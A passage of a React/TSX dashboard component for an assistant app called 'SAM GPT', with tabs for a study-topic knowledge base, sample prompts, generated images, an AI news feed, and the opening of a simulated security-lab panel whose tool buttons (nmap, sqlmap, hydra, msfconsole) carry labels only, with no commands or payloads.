        <Legend wrapperStyle={{ fontSize: 11, color: "#94a3b8" }} />
        {dataKeys.map((key: string, idx: number) => (
          <Bar key={key} dataKey={key} fill={idx === 0 ? "#06b6d4" : "#3b82f6"} radius={[4, 4, 0, 0]} />
        ))}
      </BarChart>
    );
  };

  return (
    <div className="h-full flex flex-col bg-slate-950 text-slate-100 font-sans">
      {/* Tab Selectors */}
      <div className="flex border-b border-slate-900 bg-slate-900/30 p-2 shrink-0 gap-1.5">
        <button
          id="tab-assistant"
          className={`flex-1 py-1.5 rounded-lg flex items-center justify-center gap-1.5 text-xs font-semibold tracking-tight transition-all cursor-pointer ${
            activeWorkTab === "assistant"
              ? "bg-slate-900 border border-slate-800 text-cyan-400 glow-text-cyan shadow-md"
              : "text-slate-400 hover:text-white"
          }`}
          onClick={() => setActiveWorkTab("assistant")}
        >
          <Bot className="w-4 h-4" />
          Assistant Info
        </button>

        <button
          id="tab-image"
          className={`flex-1 py-1.5 rounded-lg flex items-center justify-center gap-1.5 text-xs font-semibold tracking-tight transition-all cursor-pointer ${
            activeWorkTab === "image"
              ? "bg-slate-900 border border-slate-800 text-cyan-400 glow-text-cyan shadow-md"
              : "text-slate-400 hover:text-white"
          }`}
          onClick={() => setActiveWorkTab("image")}
        >
          <ImageIcon className="w-4 h-4" />
          Illustration
        </button>



        <button
          id="tab-news"
          className={`flex-1 py-1.5 rounded-lg flex items-center justify-center gap-1.5 text-xs font-semibold tracking-tight transition-all cursor-pointer ${
            activeWorkTab === "news"
              ? "bg-slate-900 border border-slate-800 text-cyan-400 glow-text-cyan shadow-md"
              : "text-slate-400 hover:text-white"
          }`}
          onClick={() => setActiveWorkTab("news")}
        >
          <Newspaper className="w-4 h-4" />
          AI News
        </button>



        <button
          id="tab-math"
          className={`flex-1 py-1.5 rounded-lg flex items-center justify-center gap-1.5 text-xs font-semibold tracking-tight transition-all cursor-pointer ${
            activeWorkTab === "math"
              ? "bg-slate-900 border border-slate-800 text-cyan-400 glow-text-cyan shadow-md"
              : "text-slate-400 hover:text-white"
          }`}
          onClick={() => setActiveWorkTab("math")}
        >
          <Calculator className="w-4 h-4" />
          Math Hub
        </button>
      </div>

      {/* Main Panel Content - Scrollable */}
      <div className="flex-1 overflow-y-auto p-4 space-y-4">
        {/* TABS 0: AI Assistant Knowledge & Info Hub */}
        {activeWorkTab === "assistant" && (
          <div className="space-y-4 animate-fadeIn">
            {/* Main Header Card */}
            <div className="bg-gradient-to-r from-blue-900/45 to-indigo-900/40 border border-indigo-500/25 p-4 rounded-2xl shadow-xl flex items-center justify-between">
              <div className="space-y-1">
                <div className="flex items-center gap-2">
                  <div className="py-0.5 px-2 rounded bg-indigo-500/20 text-indigo-400 text-[10px] font-semibold tracking-wider uppercase border border-indigo-500/30">
                    Active Agent
                  </div>
                  <span className="text-[10px] text-slate-400 font-mono">v3.5 Core</span>
                </div>
                <h2 className="text-sm font-bold text-white tracking-tight">SAM GPT Knowledge Base</h2>
                <p className="text-[11px] text-indigo-200">Interactive telemetry hub, parameter sandbox & capabilities lookup</p>
              </div>
              <div className="w-12 h-12 bg-indigo-500/10 border border-indigo-500/30 rounded-xl flex items-center justify-center text-indigo-400 shrink-0">
                <Bot className="w-6 h-6 animate-pulse" />
              </div>
            </div>

            {/* Matrix of Core Features & API Status */}
            <div className="grid grid-cols-2 md:grid-cols-4 gap-2.5">
              {[
                { name: "2D Vector Composer", desc: "Aesthetic illustrations", active: true },
                { name: "3D Volumetric Modeller", desc: "Render compositions", active: true },
                { name: "8K DSLR Photo Renderer", desc: "Cinematic realism", active: true },
                { name: "Speech Synth (TTS)", desc: "Web voice readout", active: true },
                { name: "Speech Input (STT)", desc: "Cross-platform voice mic", active: true },
                { name: "Grounding Search", desc: "Live Google grounding", active: true },
                { name: "Math Equation Proofs", desc: "Formula layout engine", active: true },
                { name: "SecOps Exploit shell", desc: "CVE risk simulator", active: true },
              ].map((cap, i) => (
                <div key={i} className="bg-slate-900/40 border border-slate-800 p-2.5 rounded-xl flex items-start gap-2 h-full">
                  <div className="mt-0.5 p-0.5 bg-emerald-500/15 text-emerald-400 border border-emerald-500/25 rounded">
                    <CheckCircle className="w-3 h-3" />
                  </div>
                  <div className="min-w-0">
                    <h4 className="text-[11px] font-bold text-slate-200 leading-tight truncate">{cap.name}</h4>
                    <p className="text-[9px] text-slate-500 leading-none mt-1 truncate">{cap.desc}</p>
                  </div>
                </div>
              ))}
            </div>

            {/* Comprehensive Biology Student Hub Portal */}
            <BiologyPortal />

            {/* Comprehensive Physics Student Hub Portal */}
            <PhysicsPortal />

            {/* Comprehensive Chemistry Student Hub Portal */}
            <ChemistryPortal />

            {/* Comprehensive Mathematics Student Hub Portal */}
            <MathematicsPortal />

            {/* Comprehensive Computer Science Student Hub Portal */}
            <ComputerSciencePortal />

            {/* Core Assistant Knowledge Base Lookup Database */}
            <div className="bg-slate-900/40 border border-slate-800 p-4 rounded-2xl shadow-lg space-y-4">
              <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2.5 pb-2.5 border-b border-slate-800/60">
                <div className="flex items-center gap-2">
                  <Database className="w-4 h-4 text-purple-400" />
                  <div>
                    <h3 className="text-xs font-bold text-slate-200 uppercase tracking-wide font-mono">AI Brain Loaded Knowledge (Indexed Vectors)</h3>
                    <p className="text-[10px] text-slate-500 leading-none mt-1">Explore structured domain knowledge currently ingested into SAM's weights</p>
                  </div>
                </div>
                {/* Fast Search input */}
                <div className="relative">
                  <input
                    type="text"
                    value={assistantKnowledgeSearch}
                    onChange={(e) => setAssistantKnowledgeSearch(e.target.value)}
                    placeholder="Search ingested variables..."
                    className="w-full sm:w-44 text-[10px] py-1 pl-6 pr-2 bg-slate-950 border border-slate-850 hover:border-slate-800 focus:border-purple-500/50 rounded-lg text-white outline-none placeholder:text-slate-600 transition-all font-mono"
                  />
                  <Search className="w-3 h-3 text-slate-600 absolute left-2 top-2" />
                </div>
              </div>

              <div className="flex flex-wrap gap-1 px-1 py-1 bg-slate-950/45 rounded-xl border border-slate-850/75">
                {[
                  { id: "all", label: "📚 All Domains" },
                  { id: "tech", label: "💻 Neuro-Logic & Core Tech" },
                  { id: "space_science", label: "🧪 Physics & Astronomy" },
                  { id: "biology", label: "🧬 Biology Subject Hub" },
                  { id: "humanities_history", label: "🌍 Civilizations & Linguistics" },
                  { id: "art_cognitive", label: "🧠 Mental Models & Artistry" },
                ].map((btn) => (
                  <button
                    key={btn.id}
                    onClick={() => setKnowledgeCategoryFilter(btn.id as any)}
                    className={`px-3 py-1 pb-1.5 rounded-lg border text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                      knowledgeCategoryFilter === btn.id
                        ? "bg-purple-950/50 border-purple-500/40 text-purple-300"
                        : "bg-slate-950/35 border-transparent text-slate-400 hover:text-white hover:bg-slate-900"
                    }`}
                  >
                    {btn.label}
                  </button>
                ))}
              </div>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-3.5 max-h-[300px] overflow-y-auto pr-1">
                {[
                  // TECH & NEURAL NETWORKS
                  {
                    cat: "NEURAL LOGIC",
                    type: "tech",
                    title: "Transformer Attentions & Self-Query Matrix",
                    desc: "Details core matrix computations: Attention(Q,K,V) = softmax(Q K^T / sqrt(d_k)) V. Ingests context windows via rotary position embeddings (RoPE) and tracks multi-head queries.",
                  },
                  {
                    cat: "CYBERPOSTURE",
                    type: "tech",
                    title: "Zero-Day Exploit Audits & Firewall Buffers",
                    desc: "Analyzes TCP buffer overflows, memory leakage in unmanaged system languages, sanitization routines, and AES-256 symmetric cipher blocks to prevent data leaks.",
                  },
                  {
                    cat: "COMPUTING ARCHITECTURES",
                    type: "tech",
                    title: "Compiler Optimization, Assembly & Memory Safety",
                    desc: "Tracks execution stacks vs heaps, garbage collection algorithms, Rust borrowing lifetimes, and instruction piping on ARM and x84 silicon processors.",
                  },
                  {
                    cat: "DISCRETE SYSTEMS",
                    type: "tech",
                    title: "Dijkstra Multi-routing & A* Pathfinders",
                    desc: "Optimal paths using priority heaps. Evaluates dynamic state variables, heuristic coordinate distances, and dynamic grid cost functions.",
                  },
                  {
                    cat: "LLM REASONS",
                    type: "tech",
                    title: "Chain of Thought (CoT) & Backtracking Search",
                    desc: "Evaluates multi-turn tree-of-thought pathways. Implements entropy scoring and self-correction weights to prevent logical hallucinations.",
                  },
                  {
                    cat: "SPEECH SYSTEMS",
                    type: "tech",
                    title: "Fast Fourier Transform & Audio Waves Synthesis",
                    desc: "Translates text tokens into physical frequency formats using digital signal processing oscillators and outputs interactive real-time visual waves.",
                  },

                  // SPACE & SCIENCE
                  {
                    cat: "SPACE PHYSICS",
                    type: "space_science",
                    title: "Orbital Mechanics & Three-Body Gravitational Equilibrium",
                    desc: "Solves exact orbital state vectors using Kepler's Equation M = E - e sin E, and evaluates Lagrange points L1-L5 for planetary satellite positions.",
                  },
                  {
                    cat: "QUANTUM CHEMISTRY",
                    type: "space_science",
                    title: "Schrödinger Wave Equations & Electron Orbitals",
                    desc: "Computes subatomic particle probabilities within orbitals using wave function solutions that dictate chemical bond valence structures.",
                  },
                  {
                    cat: "CLASSICAL MECHANICS",
                    type: "space_science",
                    title: "Equilibrium forces, Tension, & Vector Torques",
                    desc: "Models structural forces acting on rigid bodies: balances sum of translational force (ΣF = 0) and sum of perpendicular torque vectors (Στ = r x F = 0) and static cable tensions.",
                  },
                  {
                    cat: "ELECTROMAGNETISM",
                    type: "space_science",
                    title: "Ohm's Law, Resistive Circuits, & Kirchoff Node Rules",
                    desc: "Applies voltage potential dividing across series/parallel resistors, junction current conservation (ΣI_in = ΣI_out), and closed-loop electrical conservation (ΣΔV = 0).",
                  },
                  {
                    cat: "THERMODYNAMICS",
                    type: "space_science",
                    title: "Thermal Gas Pressure Engines & Carnot Limits",
                    desc: "Traces dynamic gas expansion: maps isothermal boundaries, adiabatic compression state skips, and Carnot temperature constraints driving maximum heat cycle efficiencies.",
                  },
                  {
                    cat: "RELATIVISTIC PHYSICS",
                    type: "space_science",
                    title: "Lorentz Transform Dilation & Length Contraction",
                    desc: "Evaluates relativistic Lorentz transformations: calculates time dilation factors and spaces shrinkage percentages experienced by objects soaring at substantial fractions of speed c.",
                  },
                  {
                    cat: "MOLECULAR BIOLOGY",
                    type: "biology",
                    title: "DNA Replication & Semiconservative Polymerization",
                    desc: "Unpacks replication bubble mechanics, helicase unwinding, RNA primase lagging-strand Okazaki fragments, and DNA polymerase proofreading loops.",
                  },
                  {
                    cat: "GENE TRANSCRIPTION",
                    type: "biology",
                    title: "RNA Splicing, Spliceosome, & mRNA Synthesis",
                    desc: "Details RNA polymerase II binding to promoter regions (TATA box), post-transcriptional modifications including 5' capping, 3' poly-A tail addition, and intron removal by spliceosomes.",
                  },
                  {
                    cat: "PROTEIN TRANSLATION",
                    type: "biology",
                    title: "Ribosomal Codon Sequences & Polypeptide Synthesis",
                    desc: "Explains mRNA codon pairing with tRNA anticodons in the A, P, and E ribosomal binding sites, peptide bond formation, and translation termination factors.",
                  },
                  {
                    cat: "CELL RESPIRATION",
                    type: "biology",
                    title: "Aerobic Respiration: Glycolysis, Krebs Cycle & ETC",
                    desc: "Traces glucose oxidation: glycolysis in cytoplasm yielding 2 pyruvate, pyruvate decarboxylation, the mitochondrial matrix citric acid cycle yielding NADH/FADH2, and the inner membrane electron transport chain driving ATP synthase for ~32-36 ATP equivalents.",
                  },
                  {
                    cat: "PHOTOSYNTHESIS",
                    type: "biology",
                    title: "Light Reactions & Calvin Carbon Fixation Cycle",
                    desc: "Deconstructs photolysis in Photosystem II (PSII), electron flow via plastoquinone to PSI driving NADPH production, and the dark Calvin cycle where Rubisco fixes CO2 into glyceraldehyde 3-phosphate (G3P) using ATP.",
                  },
                  {
                    cat: "MENDELIAN GENETICS",
                    type: "biology",
                    title: "Laws of Segregation, Ind. Assortment & Codominance",
                    desc: "Prepares students to calculate crosses: explores alleles segregation, phenotype ratios (3:1 monohybrid, 9:3:3:1 dihybrid), incomplete dominance, codominance, sex-linked pedigree tracks, and non-disjunction meiosis aberrations.",
                  },
                  {
                    cat: "NEUROBIOLOGY",
                    type: "biology",
                    title: "Action Potential Propagation & Action Potential Synapse",
                    desc: "Outlines resting potential maintenance (-70mV via Na+/K+ pump), rapid depolarization to +40mV via voltage-gated Na+ channels opening, repolarization via K+ efflux, and calcium-triggered neurotransmitter vesicles docking.",
                  },
                  {
                    cat: "IMMUNOLOGY MEMORY",
                    type: "biology",
                    title: "Innate vs Adaptive Defenses & Antibody Clonal Selection",
                    desc: "Reviews leukocyte responses (phagocytes, antigen representation via MHC II), Helper T-cell cytokine cascades, clonal selection of B-cells to plasma cells producing specific immunoglobulin (IgG/IgM), and immunological memory.",
                  },
                  {
                    cat: "EVOLUTIONARY BIOLOGY",
                    type: "biology",
                    title: "Natural Selection Forces, Gene Flow & Bottleneck Drift",
                    desc: "Explains non-random survival where selective pressures act on phenotypes, altering genotypic frequencies. Details genetic drift, founder effects, Hardy-Weinberg equilibrium criteria, and post-zygotic speciation boundaries.",
                  },
                  {
                    cat: "PLANT SYSTEMATICS",
                    type: "biology",
                    title: "Xylem Cohesion-Tension Transport & Phloem Translocation",
                    desc: "Explains cohesive hydrogen bonding of water molecules in xylem tracheids pulled by leaf transpiration tension, alongside source-sink phloem translocation of sucrose driven by pressure-flow active transport.",
                  },
                  {
                    cat: "ECOSYSTEM ENERGETICS",
                    type: "biology",
                    title: "Trophic Levels, 10% Biomass Law, & Biogeochemical Cycles",
                    desc: "Defines primary productivity, energy dissipation limits (only 10% of energy transfers upwards), nitrogen fixation by root bacteria (Rhizobium), and global carbon sequestration balances.",
                  },
                  {
                    cat: "CELL DIVISION",
                    type: "biology",
                    title: "Eukaryotic Mitosis vs Meiotic Recombination",
                    desc: "Compares somatic diploid mitosis (prophase to telophase/cytokinesis) against gamete haploid meiosis. Details crossing over in Prophase I, sister chromatid independent assortment, and chromosome karyotypes.",
                  },
                  {
                    cat: "HOMEOSTASIS SYSTEMS",
                    type: "biology",
                    title: "Endocrine Feedback loops, Insulin, & Thermoregulation",
                    desc: "Illustrates negative feedback, physiological set points, hypothalamus monitoring, and pancreatic blood glucose control via antagonistic insulin and glucagon hormone secretions.",
                  },
                  {
                    cat: "BIOLOGY LAB METHODS",
                    type: "biology",
                    title: "Polymerase Chain Reaction (PCR) & Gel Electrophoresis",
                    desc: "Essential exam lab techniques: thermal denaturation cycles (95°C), primer annealing (55°C), Taq polymerase elongation (72°C), and sizing DNA fragments on agarose gels based on negative charge migration toward the positive anode.",
                  },
                  {
                    cat: "CLIMATE BIOMES",
                    type: "biology",
                    title: "Biosphere Biomes & Abiotic Environmental Influences",
                    desc: "Characterizes earth biomes (tundra, taiga, temperate deciduous forest, tropical rainforest, deserts) by precipitation curves, temperature brackets, and key adaptive species behaviors.",
                  },
                  {
                    cat: "CLIMATE SYSTEMS",
                    type: "space_science",
                    title: "Thermohaline Circulation & Atmospheric Jet Streams",
                    desc: "Models global ocean density conveyor belts driven by salinity and warm-water thermal currents, alongside Coriolis forces steering planetary jet streams.",
                  },

                  // HUMANITIES & HISTORY
                  {
                    cat: "WORLD HISTORY",
                    type: "humanities_history",
                    title: "The Silk Road Exchange & Renaissance Humanism",
                    desc: "Covers trade networks from Chang'an to Antioch facilitating globalization, and the cultural shift from medieval scholasticism to empirical scientific methods.",
                  },
                  {
                    cat: "GEOPOLITICAL ECONOMICS",
                    type: "humanities_history",
                    title: "Bretton Woods Accords, Fiat Currency & Global Tariffs",
                    desc: "Analyzes international monetary architectures, sovereign debt mechanics, central bank liquidity operations, and modern comparative trade models.",
                  },
                  {
                    cat: "DIGITAL LINGUISTICS",
                    type: "humanities_history",
                    title: "Syntactic Tree Parsers & Semantic Drift Metrics",
                    desc: "Performs hierarchical syntax tree branching, tracks etymological mutations across centuries, and measures semantic vector drifts over time.",
                  },
                  {
                    cat: "ANCIENT MYTHOLOGY",
                    type: "humanities_history",
                    title: "Comparative Archetypes & Narrative Monomyths",
                    desc: "Maps matching hero myths, flood legends, and cosmological start stories across Sumerian, Mesoamerican, and Greco-Roman traditions.",
                  },

                  // COGNITIVE & ART
                  {
                    cat: "COGNITIVE PSYCHOLOGY",
                    type: "art_cognitive",
                    title: "System 1 vs System 2 & Cognitive Bias Heuristics",
                    desc: "Balances fast intuitive responses against expensive deliberative calculation. Tracks human biases including anchoring, confirmation bias, and loss aversion.",
                  },
                  {
                    cat: "EPISTEMOLOGY",
                    type: "art_cognitive",
                    title: "Empiricism vs Rationalism & Turing Criterion",
                    desc: "Critiques human sensory observation limits (Locke, Kant) versus pure deductive logic, and implements criteria for digital consciousness.",
                  },
                  {
                    cat: "CREATIVE ARTISTRY",
                    type: "art_cognitive",
                    title: "Renaissance Perspectives & Isometric Projections",
                    desc: "Applies linear algebra focal points, golden ratios in architectural alignments, and depth cues for 2D, 3D and photograph compositions.",
                  },
                  {
                    cat: "MUSICOLOGY THEORY",
                    type: "art_cognitive",
                    title: "Symphonic Fugue Orchestration & Frequencies",
                    desc: "Structures multi-voice counterpoint mathematical intervals, equal temperament frequencies, and harmonic progression waves.",
                  },
                  {
                    cat: "WORLD LITERATURE",
                    type: "art_cognitive",
                    title: "Magical Realism & Narrative Framing Polyphony",
                    desc: "Delineates dream-state blend styles (Marquez), interior monologues (Woolf), and complex multi-perspective framing systems.",
                  }
                ]
                  .filter((item) => {
                    const matchesSearch =
                      item.title.toLowerCase().includes(assistantKnowledgeSearch.toLowerCase()) ||
                      item.cat.toLowerCase().includes(assistantKnowledgeSearch.toLowerCase()) ||
                      item.desc.toLowerCase().includes(assistantKnowledgeSearch.toLowerCase());
                    const matchesCategory =
                      knowledgeCategoryFilter === "all" || item.type === knowledgeCategoryFilter;
                    return matchesSearch && matchesCategory;
                  })
                  .map((item, idx) => (
                    <div key={idx} className="bg-slate-950/45 p-3 rounded-xl border border-slate-850 hover:border-slate-800 transition-all duration-200 space-y-1.5 hover:scale-[1.01] hover:bg-slate-900/60 shadow-sm">
                      <div className="flex justify-between items-center gap-2">
                        <span className="text-[9px] font-mono text-purple-400 font-bold bg-purple-500/10 border border-purple-500/20 px-1.5 py-0.5 rounded uppercase leading-none">
                          {item.cat}
                        </span>
                        <span className="text-[8px] font-mono text-slate-500 uppercase tracking-widest">
                          {item.type}
                        </span>
                      </div>
                      <h4 className="text-[11px] font-bold text-slate-100">{item.title}</h4>
                      <p className="text-[10px] text-slate-400 leading-relaxed">{item.desc}</p>
                    </div>
                  ))}
              </div>
            </div>

            {/* AI Assistant One-click Prompt Injector Library */}
            <div className="bg-slate-900/40 border border-slate-800 p-4 rounded-2xl shadow-lg space-y-3">
              <div className="flex items-center gap-2 pb-2">
                <Sparkles className="w-4 h-4 text-emerald-400 animate-pulse" />
                <div>
                  <h3 className="text-xs font-bold text-slate-200 uppercase tracking-wide font-semibold">Direct Copy prompt patterns</h3>
                  <p className="text-[10px] text-slate-500 leading-none mt-1">Copy these sample prompts to paste into your chat text input line</p>
                </div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
                {[
                  {
                    id: 1,
                    tag: "IMAGE COMPO",
                    text: "Create a 3D picture of a deep cosmic Mars base in cinematic photography style, highly detailed render",
                  },
                  {
                    id: 2,
                    tag: "CYBERPOSTURE",
                    text: "Explain standard zero-day vulnerabilities in a clean text layout, including standard pen-test mitigation strategies",
                  },
                  {
                    id: 3,
                    tag: "MATH & FORMULA",
                    text: "Solve a dynamic proof of Euler's golden spiral sequence with mathematical step formulas",
                  },
                ].map((item) => (
                  <div
                    key={item.id}
                    className="p-3 bg-slate-950/70 border border-slate-850 hover:border-slate-800 rounded-xl relative group flex flex-col justify-between"
                  >
                    <div>
                      <span className="text-[8px] font-mono text-emerald-400 font-bold bg-emerald-500/10 border border-emerald-500/20 px-1 rounded uppercase">
                        {item.tag}
                      </span>
                      <p className="text-[10.5px] text-slate-300 mt-2 italic leading-relaxed">
                        "{item.text}"
                      </p>
                    </div>
                    <button
                      onClick={() => {
                        navigator.clipboard.writeText(item.text);
                        setCopiedQueryId(item.id);
                        setTimeout(() => setCopiedQueryId(null), 2000);
                      }}
                      className="mt-3 py-1 bg-slate-900 hover:bg-slate-800 border border-slate-800 text-[9px] font-mono text-slate-400 hover:text-white rounded-md flex items-center justify-center gap-1 cursor-pointer transition-all uppercase"
                    >
                      {copiedQueryId === item.id ? (
                        <>
                          <Check className="w-2.5 h-2.5 text-emerald-400" /> Copied!
                        </>
                      ) : (
                        <>
                          <Copy className="w-2.5 h-2.5" /> Copy Prompt
                        </>
                      )}
                    </button>
                  </div>
                ))}
              </div>
            </div>
          </div>
        )}

        {/* TABS 1: Images */}
        {activeWorkTab === "image" && (
          <div className="space-y-4 animate-fadeIn">
            {currentImageUrl ? (
              <div className="rounded-2xl overflow-hidden border border-slate-800/80 bg-slate-900/40 p-3 space-y-3.5 shadow-xl">
                <div className="relative group rounded-xl overflow-hidden aspect-square flex items-center justify-center bg-slate-950">
                  <img
                    src={currentImageUrl}
                    alt={currentImagePrompt || "SAM GPT generated"}
                    className="object-cover w-full h-full transition-transform duration-500 hover:scale-105"
                    referrerPolicy="no-referrer"
                  />
                  <div className="absolute inset-x-0 bottom-0 p-3 bg-gradient-to-t from-slate-950/90 via-slate-950/40 to-transparent flex justify-between items-end opacity-0 group-hover:opacity-100 transition-opacity duration-300">
                    <p className="text-[10px] text-slate-300 line-clamp-2 max-w-[70%] italic">
                      {currentImagePrompt}
                    </p>
                    <button
                      id="download-hover-btn"
                      onClick={handleDownloadImage}
                      className="p-1 px-2.5 bg-cyan-500 hover:bg-cyan-600 rounded-lg text-white transition-all text-[11px] font-semibold flex items-center gap-1 cursor-pointer"
                    >
                      {downloading ? "Saving..." : <><Download className="w-3 h-3" /> Save</>}
                    </button>
                  </div>
                </div>

                <div className="space-y-2">
                  <div className="flex items-center justify-between">
                    <span className="text-[10px] font-mono tracking-widest text-cyan-400 font-bold uppercase">
                      Generated Asset
                    </span>
                    <button
                      id="download-bottom-btn"
                      onClick={handleDownloadImage}
                      className="flex items-center gap-1 px-3 py-1 bg-slate-800 hover:bg-slate-700 hover:text-white text-slate-300 rounded-lg border border-slate-750 transition-all font-medium text-xs cursor-pointer"
                    >
                      {downloading ? (
                        <>
                          <Check className="w-3.5 h-3.5 text-cyan-400" />
                          Downloaded
                        </>
                      ) : (
                        <>
                          <Download className="w-3.5 h-3.5" />
                          Download HQ
                        </>
                      )}
                    </button>
                  </div>
                  <blockquote className="p-3 rounded-lg border-l-2 border-cyan-500 bg-slate-950/80 text-xs text-slate-300 leading-relaxed italic">
                    "{currentImagePrompt}"
                  </blockquote>
                </div>
              </div>
            ) : (
              <div className="h-[50vh] flex flex-col items-center justify-center text-center p-6 rounded-2xl border border-dashed border-slate-800 bg-slate-900/10">
                <div className="w-16 h-16 rounded-2xl bg-slate-900 flex items-center justify-center border border-slate-800 mb-4 shadow-xl">
                  <ImageIcon className="w-7 h-7 text-slate-500 animate-pulse" />
                </div>
                <h3 className="font-sans font-bold text-sm text-gray-200">Creative Studio Offline</h3>
                <p className="text-xs text-slate-500 mt-1.5 max-w-xs leading-relaxed">
                  Enter an image prompt like <span className="text-cyan-400 font-mono">"Create Image of a futuristic cyberpunk cityscape"</span> in the chat, or tap <span className="font-semibold text-slate-300">Create Image</span> to launch the creator agent.
                </p>
              </div>
            )}
          </div>
        )}



        {/* TABS 3: Artificial Intelligence News Feed */}
        {activeWorkTab === "news" && (
          <div className="space-y-4 animate-fadeIn">
            {/* News Hub Header */}
            <div className="flex items-center justify-between shrink-0 bg-cyan-950/20 border border-cyan-900/30 p-3 rounded-2xl shadow-md">
              <div className="flex items-center gap-2">
                <div className="p-1 px-2.5 rounded bg-cyan-500/20 text-cyan-400 text-xs font-bold font-mono">
                  LIVE
                </div>
                <div>
                  <h3 className="text-xs font-bold text-slate-200">Google Grounded AI Intelligence</h3>
                  <p className="text-[10px] text-slate-500">Live search queries active</p>
                </div>
              </div>
              <button
                id="refresh-news-feed-btn"
                onClick={onRefreshNews}
                disabled={loadingNews}
                className="p-1.5 rounded-lg border border-slate-800 bg-slate-900 hover:bg-slate-800 hover:text-white text-slate-300 shadow-inner flex items-center gap-1 text-[11px] font-semibold cursor-pointer disabled:opacity-50"
              >
                <RefreshCw className={`w-3.5 h-3.5 ${loadingNews ? "animate-spin" : ""}`} />
                Check Feed
              </button>
            </div>

            {loadingNews ? (
              <div className="space-y-4">
                {[1, 2, 3].map((num) => (
                  <div
                    key={num}
                    className="p-3.5 h-32 rounded-2xl animate-shimmer border border-slate-900 bg-slate-900/10"
                  />
                ))}
              </div>
            ) : newsItems.length === 0 ? (
              <div className="h-[40vh] flex flex-col items-center justify-center text-center p-6">
                <Newspaper className="w-8 h-8 text-slate-600 mb-2" />
                <p className="text-xs text-slate-500">Could not retrieve news feed currently. Please retry.</p>
              </div>
            ) : (
              <div className="space-y-3.5">
                {newsItems.map((item, idx) => (
                  <div
                    key={idx}
                    className="group flex flex-col p-4 rounded-2xl border border-slate-850 bg-slate-900/20 hover:bg-slate-900/40 transition-all duration-300 shadow-lg space-y-2.5"
                  >
                    <div className="flex items-center justify-between text-[10px]">
                      <div className="flex items-center gap-1.5 text-slate-400 font-semibold font-mono">
                        <Building className="w-3.5 h-3.5 shrink-0 text-cyan-400" />
                        {item.source}
                      </div>
                      <div className="flex items-center gap-1.5 text-slate-500 font-medium">
                        <Calendar className="w-3.5 h-3.5 shrink-0" />
                        {item.date}
                      </div>
                    </div>

                    <div className="space-y-1">
                      <h4 className="font-sans font-bold text-xs text-slate-100 group-hover:text-cyan-400 transition-colors leading-tight">
                        {item.title}
                      </h4>
                      <p className="text-[11px] text-slate-400 leading-relaxed">
                        {item.summary}
                      </p>
                    </div>

                    <div className="flex items-center justify-between pt-1.5 border-t border-slate-900 text-[10px] font-bold">
                      <span className="font-mono text-[9px] px-2 py-0.5 rounded-full bg-slate-950 border border-slate-800 text-slate-400">
                        #{item.searchKeyword}
                      </span>
                      <a
                        href={`https://www.google.com/search?q=${encodeURIComponent(item.searchKeyword)}`}
                        target="_blank"
                        rel="noreferrer"
                        className="text-cyan-400 flex items-center gap-0.5 hover:underline"
                      >
                        Search Grounding <ArrowRight className="w-3 h-3" />
                      </a>
                    </div>
                  </div>
                ))}
              </div>
            )}
          </div>
        )}

        {/* TABS 4: Cybersecurity & Ethical Hacking Hub */}
        {activeWorkTab === "hacking" && (
          <div className="space-y-5 animate-fadeIn">
            {/* SecOps Hub Header */}
            <div className="flex items-center justify-between bg-slate-900/60 border border-slate-800 p-4 rounded-2xl shadow-xl">
              <div className="flex items-center gap-2.5">
                <div className="w-10 h-10 rounded-xl bg-cyan-950/40 border border-cyan-800/50 flex items-center justify-center text-cyan-400">
                  <Shield className="w-5 h-5 animate-pulse" />
                </div>
                <div>
                  <h3 className="text-xs font-bold text-slate-100 flex items-center gap-1.5 uppercase tracking-wide">
                    SecOps & Ethical Hacking Lab
                    <span className="text-[9px] bg-cyan-500/10 text-cyan-400 border border-cyan-500/20 px-1.5 py-0.5 rounded">V4.95</span>
                  </h3>
                  <p className="text-[10px] text-slate-400 leading-none mt-1">Interactive security modules & pedagogical exploit simulations</p>
                </div>
              </div>
            </div>

            {/* SECTION 1: Interactive Sandbox Terminal */}
            <div className="border border-slate-900 rounded-2xl bg-slate-950 overflow-hidden shadow-2xl">
              <div className="bg-slate-900/50 border-b border-slate-900 px-3.5 py-2.5 flex items-center justify-between">
                <div className="flex items-center gap-2">
                  <Terminal className="w-4 h-4 text-emerald-400" />
                  <span className="text-[10px] font-mono font-bold text-slate-200 uppercase tracking-widest">
                    Interactive Security Shell
                  </span>
                </div>
                <div className="flex items-center gap-1.5">
                  <span className="w-2 h-2 rounded-full bg-emerald-500 animate-pulse"></span>
                  <span className="text-[9px] font-mono text-emerald-500">READY</span>
                </div>
              </div>

              {/* Tool selector rail */}
              <div className="bg-slate-900/20 border-b border-slate-900/60 p-2 flex gap-1.5 overflow-x-auto">
                <button
                  onClick={() => handleRunSimCommand("nmap")}
                  disabled={simRunning}
                  className={`flex-1 shrink-0 py-1.5 px-3 rounded text-[10px] font-mono font-bold border transition-all cursor-pointer ${
                    simCommand === "nmap"
                      ? "bg-emerald-950/30 border-emerald-500/40 text-emerald-400"
                      : "bg-slate-900/40 border-slate-800 text-slate-400 hover:text-slate-200"
                  }`}
                >
                  nmap scan
                </button>
                <button
                  onClick={() => handleRunSimCommand("sqlmap")}
                  disabled={simRunning}
                  className={`flex-1 shrink-0 py-1.5 px-3 rounded text-[10px] font-mono font-bold border transition-all cursor-pointer ${
                    simCommand === "sqlmap"
                      ? "bg-emerald-950/30 border-emerald-500/40 text-emerald-400"
                      : "bg-slate-900/40 border-slate-800 text-slate-400 hover:text-slate-200"
                  }`}
                >
                  sqlmap inject
                </button>
                <button
                  onClick={() => handleRunSimCommand("hydra")}
                  disabled={simRunning}
                  className={`flex-1 shrink-0 py-1.5 px-3 rounded text-[10px] font-mono font-bold border transition-all cursor-pointer ${
                    simCommand === "hydra"
                      ? "bg-emerald-950/30 border-emerald-500/40 text-emerald-400"
                      : "bg-slate-900/40 border-slate-800 text-slate-400 hover:text-slate-200"
                  }`}
                >
                  hydra brute
                </button>
                <button
                  onClick={() => handleRunSimCommand("metasploit")}
                  disabled={simRunning}
                  className={`flex-1 shrink-0 py-1.5 px-3 rounded text-[10px] font-mono font-bold border transition-all cursor-pointer ${
                    simCommand === "metasploit"
                      ? "bg-emerald-950/30 border-emerald-500/40 text-emerald-400"
                      : "bg-slate-900/40 border-slate-800 text-slate-400 hover:text-slate-200"
                  }`}
                >
                  msfconsole exploit
                </button>
              </div>

              {/* Terminal Screen */}
